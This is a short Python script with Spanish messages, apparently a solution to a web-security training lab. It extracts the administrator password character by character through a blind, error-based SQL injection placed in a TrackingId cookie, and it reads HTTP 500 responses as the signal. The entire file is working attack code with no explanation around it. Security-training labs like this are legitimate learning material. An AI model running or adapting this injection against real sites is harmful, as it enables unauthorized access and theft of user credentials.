#!/usr/bin/env python3

from pwn import *
from termcolor import colored
import requests
import sys
import signal
import string

def def_handler(sig, frame):
    print(colored(f"\n\n[!] Saliendo..", 'red'))
    sys.exit(1)

# Ctrl+C
signal.signal(signal.SIGINT, def_handler)

characters = string.ascii_letters + string.digits

def makeSQL():
    p1 = log.progress("SQLI")
    p1.status("Iniciando ataque de fuerza bruta")
    time.sleep(2)
    
    password = ""
    p2 = log.progress("Password")
    for position in range(1, 21):
        for character in characters:
            cookies = {
                'TrackingId': f'rnuG5hD4ruJPoqgq\'||(select case when substr(password,{position},1)=\'{character}\' then to_char(1/0) else \'\' end from users where username=\'administrator\')||\'',
                'session':'7RWLxWYB5Js8uboy4mybaDv0sjpM2DMI'
            }

            r = requests.get("https://0a5e00e803238d5b80560822005600de.web-security-academy.net", cookies=cookies)
            
            if r.status_code == 500:
                password += character
                p2.status(password)
                break

if __name__ == '__main__':
    makeSQL()
